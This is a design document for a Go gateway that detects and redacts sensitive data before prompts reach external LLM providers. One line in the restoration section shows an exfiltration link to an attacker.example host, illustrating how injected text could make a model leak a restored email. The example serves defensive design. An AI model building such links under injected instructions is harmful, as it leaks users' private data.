# Privacy-Preserving LLM Gateway: Design

Organizations send sensitive data to external LLM providers: internal documents, source code, credentials, client data. Even with no-training agreements, that data can be retained, logged, or exposed in an incident.

The gateway sits between applications and providers. It detects sensitive data in each request and applies a policy before anything leaves: **allow**, **redact**, **block**, or **route to a local model**. Redaction is reversible. Values are swapped for placeholders, and the real values are put back into the response, so the user gets a useful answer while the provider never sees the data.

Apps connect by changing their base URL: the gateway speaks the OpenAI chat completions format.

## Goals

- Sensitive data in scope never reaches an external provider unless the policy allows it.
- Redacted prompts still get useful answers.
- Users can see what was caught and why.
- If detection can't run, nothing is sent.
- The audit log never contains prompt content.
- Several gateway instances can run together and share rate limits and policy, so rules apply the same way on every instance.

**Not in scope:** a web UI, images or files, a response cache.

## Decisions

- **Go for the gateway.** It handles many streaming connections and timeouts well, which makes failing closed simple. It ships as one small binary that's easy to run as several instances.
- **One instance first, then several.** The privacy features are built and tested on a single instance. Shared rate limits and policy come next, as a committed milestone.
- **Patterns and lists first, NER later.** Most of the data in scope can be caught with patterns, checksums and lists. Name detection (NER) is added only if the benchmark shows that names are being missed.
- **Reversible placeholders.** Plain `[REDACTED]` breaks answers. Placeholders keep the structure ("PERSON_1 emailed PERSON_2").
- **Policy in a YAML file**, reloaded when it changes.
- **Audit log in Postgres**, written in the background, with no prompt content.
- **Everything runs locally** in Docker Compose, using a mock provider by default.

## How a request flows

1. Check the caller's key, rate limit and budget.
2. Collect everything that will be sent: all messages, the system prompt, tool definitions and tool-call arguments. Only fields the chat format defines are forwarded.
3. Run all detectors at the same time, with one shared time limit.
4. Decide the action from the policy. The strictest matching rule wins.
5. Redact if needed, or pick the local model.
6. Call the provider. If the client disconnects, the call is cancelled.
7. Restore placeholders in the response.
8. Add a short note of what was caught, and write an audit entry.

```mermaid
flowchart TD
    client([Client app]) --> auth{"Valid key and<br/>within limits?"}
    auth -- No --> reject["401 or 429"]
    auth -- Yes --> detect["Detect sensitive data<br/>in everything that will be sent"]
    detect -- "detector fails" --> fail["503: nothing sent"]
    detect --> policy{"Policy"}

    policy -- allow --> external["External provider"]
    policy -- redact --> redact["Swap values for placeholders"]
    redact --> external
    policy -- route_local --> local["Local model (Ollama)"]
    policy -- block --> blocked["400: explain what was found"]

    external --> restore["Restore placeholders"]
    local --> restore
    restore --> response([Response + what was caught])

    reject -.-> log["Audit log<br/>(no prompt content)"]
    fail -.-> log
    blocked -.-> log
    response -.-> log
```

## Components

| Service | Purpose |
| :--- | :--- |
| `gateway` | The Go gateway |
| `mockprovider` | Fake LLM API for development. Logs what it receives, so tests can check nothing leaked. Has a chaos mode for errors and slow replies. |
| `postgres` | Audit log |
| `ollama` (optional) | Local model for `route_local` |
| `detector` (only if needed) | Python service for name detection |
| `benchmark` | Python scripts that measure detection. Not part of the running system. |

## Folder structure

```
privacy-llm-gateway/
├── cmd/gateway/            # starts the server and wires everything together
├── internal/
│   ├── core/               # pure logic, no network or file access
│   │   ├── detect/         # patterns, lists, checksums
│   │   ├── policy/         # rules → decision
│   │   └── redact/         # placeholders and restoring
│   ├── ports/              # interfaces: Detector, Provider, Limiter, PolicySource, AuditSink
│   ├── adapters/
│   │   ├── provider/       # mock, OpenAI, Anthropic, Ollama
│   │   ├── ratelimit/      # in memory (one instance), Redis (several)
│   │   ├── policysource/   # file (one instance), shared store (several)
│   │   ├── audit/          # Postgres
│   │   └── presidio/       # client for the detector service, if added
│   ├── pipeline/           # the request steps, one small function each
│   └── server/             # HTTP handling: validates requests, maps results to responses
├── detector/               # Python detector service, if added
├── mockprovider/
├── policies/policy.yaml
├── benchmark/
├── testdata/               # synthetic data only
├── docs/threat-model.md
└── docker-compose.yml
```

`core/` holds the privacy-critical logic and must stay pure, so it can be tested quickly without any services running. A test fails the build if anything in `core/` imports a package that touches the network, files or environment.

Everything that changes when moving to several instances sits behind an interface in `ports/`. The move means adding new adapters, not changing the pipeline.

## Detection

### What we look for

| Data | How it's found |
| :--- | :--- |
| API keys, tokens, private keys, passwords | Patterns (reusing Gitleaks rules) and an entropy check |
| Email addresses, phone numbers | Patterns |
| Student numbers, ID numbers, card numbers | Patterns, plus checksums where they exist (Luhn for cards) |
| Client names, project codenames | A configured list |
| Internal hostnames and URLs | Patterns and a list of internal domains |
| Secrets in source code | The credential patterns |
| People's names in free text | NER, if added |

### How detectors run

- All detectors run at the same time, with one time limit for all of them.
- If any detector fails or times out, the request gets `503` and nothing is sent.
- Detectors return the category and position of each finding, never the value itself.
- When findings overlap, the longest one wins.

```go
type Finding struct {
    Category string  // "email", "credential", "client_name", ...
    Start    int     // byte offset
    End      int     // byte offset
    Score    float64 // confidence, 0 to 1
}

type Detector interface {
    Detect(ctx context.Context, text string) ([]Finding, error)
}
```

### Adding name detection later

If the benchmark shows that names are being missed, add NER behind the same `Detector` interface. There are two options:

- **Presidio** ([github.com/data-privacy-stack/presidio](https://github.com/data-privacy-stack/presidio)) as a small Python service. It's mature and free, but it adds a second language and a network hop. It also counts positions in characters, so the service must convert them to byte offsets.
- **An NER model inside the gateway**, using Hugot. This keeps one language but needs extra native libraries in the build.

Either way, the service only returns categories and positions, fails closed, and is reachable only inside the private network.

## Policy

```yaml
version: 3                  # bump on every change; recorded in the audit log
default_action: allow
rules:
  - name: credentials
    detector: credential
    action: block
  - name: emails
    detector: email
    action: redact
  - name: client-names
    detector: client_name
    action: route_local
```

- **The strictest action wins:** block, then route_local, then redact, then allow.
- **If the local model is down,** a `route_local` request is blocked, never sent outside.
- **Blocking and redacting can use different confidence thresholds.** A wrong block rejects the whole request, while a wrong redaction only costs a little answer quality. So redaction can afford to catch more.
- **Reloading:** a new policy is checked before it's used. If it's invalid, the old one stays active.
- **No valid policy at startup:** a safe default built into the binary is used.

## Redaction and restoring

### Placeholders

- Each value gets a placeholder by type and order: `Jane Smith` → `[[PERSON_1]]`, `jane@example.com` → `[[EMAIL_1]]`.
- The same value always gets the same placeholder within a request.
- The mapping from placeholders to values exists only in memory, for that one request. It is never logged or stored.
- If a prompt already contains text that looks like a placeholder, that request uses a random prefix to avoid mix-ups.

### Restoring the response

- Matching allows for small changes the model makes, such as `[[Email_1]]` or `EMAIL 1`.
- A placeholder that isn't in the mapping is left as it is and counted.
- **Placeholders inside URLs are never restored.** Otherwise injected text could make the model build a link such as `https://attacker.example/?d=[[EMAIL_1]]`. The chat app would load the link and send the real value to the attacker.

### Streaming

Providers send the response in small chunks, so a placeholder can be split across two of them (`[[EMA` + `IL_1]]`). The restorer holds back any text that could be the start of a placeholder until it knows. That's never more than a few characters. A fuzz test checks that restoring a stream in chunks gives exactly the same result as restoring the whole text at once.

### Telling the user

Each response says what was caught and which rule applied, such as "1 API key blocked, 2 emails redacted". It never includes the values.

## Providers

- Mock, OpenAI, Anthropic and Ollama, all behind one `Provider` interface.
- `route_local` sends the original prompt to the local model. It never leaves the machine.
- **Later:** give each provider a trust level, and only fail over to providers that are at least as trusted.

## Logging and monitoring

| Recorded | Never recorded |
| :--- | :--- |
| Time, request ID, key ID, instance ID | Prompt or response text |
| Policy version, decision, rules matched | Detected values |
| Categories found and counts | The placeholder mapping |
| Provider used, latency, tokens | API keys |

- **Logs:** prompt text is wrapped in a type that always logs as `[redacted]`, so an accidental log line can't leak it.
- **Metrics (Prometheus):** decisions, findings by category, detector latency, provider errors. Labelled by instance.
- **Traces (OpenTelemetry):** follow a request through the gateway without recording content.

## When things fail

| Failure | What happens |
| :--- | :--- |
| A detector fails or times out | `503`, nothing sent |
| New policy is invalid | Keep the old policy |
| No policy at startup | Use the built-in safe default |
| Local model unavailable | Block |
| Provider error | `502` |
| Client disconnects | Cancel the provider call |

## Measuring how well it works

This is the project's main result, so the test data is started in week one.

**Test data** (all synthetic):
- 100–200 labelled prompts covering every category.
- Hard cases: international phone numbers, names in sentences, long numbers that aren't card numbers.
- Disguised data: base64-encoded keys, secrets split across lines, "jane dot smith at example dot com".

**What we measure:**
- **Recall and precision** for each category and each detector.
- **Leaks:** run everything through the gateway and check the mock provider's log for any real value.
- **Speed:** detection time per detector.
- **Placeholder survival:** how often the model returns placeholders unchanged.
- **Answer quality:** the same prompts sent raw, with `[REDACTED]`, and with placeholders. This is the headline chart.

**Shadow mode** runs detection without enforcing anything and records what the gateway would have done. That lets you tune rules safely.

## Running several instances

| | One instance | Several instances |
| :--- | :--- | :--- |
| Rate limits and budgets | In memory | Shared in Redis |
| Policy updates | File | Shared store, polled every few seconds |
| Detection | Inside the gateway | Detector service scaled on its own, if used |
| Deployment | One instance | Behind a load balancer (nginx) |

**The milestone:**
- Two gateway instances behind nginx.
- Rate limits and budgets shared through Redis.
- A policy change reaches both instances within a few seconds.
- Metrics from both instances, labelled by instance.
- A demo showing that a rate limit holds across both instances, and that a policy change reaches both.

**To keep this move cheap from the start:**
- The gateway keeps no state between requests, except behind the `Limiter` and `PolicySource` interfaces.
- Logs, metrics and audit entries carry an instance ID.
- Each audit entry records the policy version, so if instances briefly run different versions during an update, you can still tell which rules applied.

## Build order

1. **Skeleton:** Docker Compose, mock provider, and a gateway that forwards one request. Start the test data.
2. **Detection and policy:** patterns, lists, block and redact, audit log. First benchmark run.
3. **Placeholders:** redact and restore, without streaming yet.
4. **Streaming:** streaming restore, with fuzz tests.
5. **Policy features:** reloading, `route_local`, shadow mode.
6. **Evaluation:** answer quality comparison, disguised-data tests. Decide whether NER is needed.
7. **Several instances:** shared rate limits and policy, two instances behind nginx.

All seven steps are committed. If time runs short, cut the stretch parts of step 5 and the stretch list below, not steps 6 or 7.

## Scope

**Committed:**
- Reversible placeholders
- Detection benchmark and shadow mode
- Disguised-data tests
- Answer quality comparison
- Telling users what was caught
- Several instances sharing rate limits and policy

**Stretch:**
- NER (unless the benchmark shows it's essential)
- A policy per API key
- A command that tests a policy against sample prompts
- Trust levels and failover
- A demo with Open WebUI
- An exact-match response cache, per key, short-lived
- Policy updates pushed instantly instead of polled

## Open questions

- Confirm the data categories.
- Placeholder format: is `[[EMAIL_1]]` returned intact often enough?
- If the audit log can't keep up, should requests be dropped from the log or rejected?
- With several instances, if Redis is down, should rate limits fail open or closed?
- How do we score answer quality?
- Who owns the gateway, detection and evaluation?

## How others do it

| Gateway | Language | How it handles sensitive data |
| :--- | :--- | :--- |
| LiteLLM | Python | Separate Presidio service; can restore values |
| Kong | Lua | Separate PII service; can restore values |
| Bifrost | Go | Patterns in the gateway, plus Presidio for names |
| Portkey | TypeScript | Outside providers; redaction can't be undone |
| Databricks | Platform | Patterns and checksums; logs full requests |

What sets this project apart: reversible placeholders tested for answer quality, local routing for sensitive requests, and a published detection benchmark.

See also: [threat model](threat-model.md) and [folder structure](folder-structure.md).
